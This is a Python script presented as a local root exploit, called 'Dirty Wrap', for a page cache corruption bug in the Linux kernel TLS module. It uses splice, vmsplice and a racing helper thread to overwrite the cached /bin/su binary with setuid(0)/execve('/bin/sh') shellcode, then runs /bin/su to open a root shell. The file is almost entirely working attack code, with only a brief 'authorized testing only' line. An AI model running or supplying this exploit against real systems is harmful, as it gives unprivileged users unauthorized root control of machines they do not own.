#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
Dirty Wrap - page cache corruption bug in the Linux tls module.
Kompatibel Python 2.7 dan Python 3.x.

Run as an unprivileged user. On success it exec()s /bin/su, which now begins
with our shellcode and opens a root shell. For authorized testing only.
"""

from __future__ import print_function

import os
import sys
import socket
import ctypes
import threading
import binascii

# --- Linux socket option / flag constants -----------------------------------
SOL_TCP       = 6
TCP_ULP       = 31
SOL_TLS       = 282
TLS_TX        = 1
MSG_MORE      = 0x8000
MSG_DONTWAIT  = 0x40
SPLICE_F_MORE = 4

# AES-GCM-128 crypto_info with an all-zero key
TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(bytearray(37))

# 34-byte x86-64 shellcode: setuid(0) then execve("/bin/sh")
PAYLOAD_HEX = (
    "31ff"
    "6a6958"
    "0f05"
    "31d2"
    "52"
    "48b82f62696e2f736800"
    "50"
    "4889e7"
    "52"
    "57"
    "4889e6"
    "6a3b58"
    "0f05"
)

if hasattr(bytes, "fromhex"):
    PAYLOAD = bytes.fromhex(PAYLOAD_HEX)
else:
    PAYLOAD = binascii.unhexlify(PAYLOAD_HEX)

TARGET = "/bin/su"

# Switch the GIL often so the race-route helper thread can interleave tightly.
try:
    sys.setswitchinterval(1e-6)
except AttributeError:
    sys.setcheckinterval(1)

# libc bindings
libc = ctypes.CDLL(None)
splice = libc.splice
vmsplice = libc.vmsplice

libc_pread = libc.pread
libc_pread.restype = ctypes.c_ssize_t
libc_pread.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_long]

def pread_bytes(fd, length, offset):
    """Portable pread via libc — os.pread tidak ada di Python 2.7."""
    buf = ctypes.create_string_buffer(length)
    n = libc_pread(fd, buf, length, offset)
    if n < 0:
        raise OSError("pread failed")
    return buf.raw[:n]

# --- open the target and locate the code to overwrite -----------------------
target = os.open(TARGET, os.O_RDONLY)
entry_off = int(binascii.hexlify(pread_bytes(target, 8, 24)), 16)

# --- kTLS socket: loopback self-connect, then attach the TLS ULP ------------
sock = socket.socket()
sock.bind(("", 0))
sock.connect(sock.getsockname())
sock_fd = sock.fileno()

# Autoload tls.ko via bonding inside a fresh user+net namespace
unshare_bond = "unshare -Urn ip l a x type bond 2>/dev/null"
os.system("aa-exec -p rpm " + unshare_bond + " || " + unshare_bond)

sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)

# --- plumbing ---------------------------------------------------------------
pipe_r, pipe_w = os.pipe()
sp_a, sp_b = socket.socketpair()
sp_b_fd = sp_b.fileno()

gadget_buf = ctypes.create_string_buffer(4096)
gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)

step = [0]
payload_box = [b"\x90"]


def race_sender():
    """Race route helper: send on `sock` when the main thread cues it."""
    while True:
        if step[0] == 1:
            sock.send(payload_box[0][:1], MSG_MORE)
            step[0] = 2
        elif step[0] == 3:
            sock.send(payload_box[0], MSG_MORE)
            step[0] = 4


threading.Thread(target=race_sender, daemon=True).start()


def first_wrong_byte():
    """Index of the first payload byte not yet written, or -1 once fully written."""
    cur = pread_bytes(target, len(PAYLOAD), entry_off)
    for i in range(len(PAYLOAD)):
        c = cur[i]
        if not isinstance(c, int):
            c = ord(c)
        if c != PAYLOAD[i]:
            return i
    return -1


# --- main overwrite loop ----------------------------------------------------
deterministic = True
pos = first_wrong_byte()
while pos >= 0:
    n = min(len(PAYLOAD) - pos, 4096 - (entry_off + pos) % 4096)

    if deterministic:
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
        sp_a.send(16 * b"C")
        splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
        splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
        sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
    else:
        n = min(n, 15)
        filler = 16 - n
        payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
        step[0] = 1
        while step[0] != 2:
            pass
        sp_a.send(filler * b"C")
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
        vmsplice(pipe_w, gadget_iov, 1, 0)
        step[0] = 3
        splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
        while step[0] != 4:
            pass
        step[0] = 0

    sock.send(b"Z")
    try:
        sock.recv(1 << 20, MSG_DONTWAIT)
    except OSError:
        pass

    nxt = first_wrong_byte()
    if deterministic and nxt == pos:
        deterministic = False
    pos = nxt

# /bin/su's page cache now begins with our shellcode; exec it to get root.
os.execl(TARGET, TARGET)
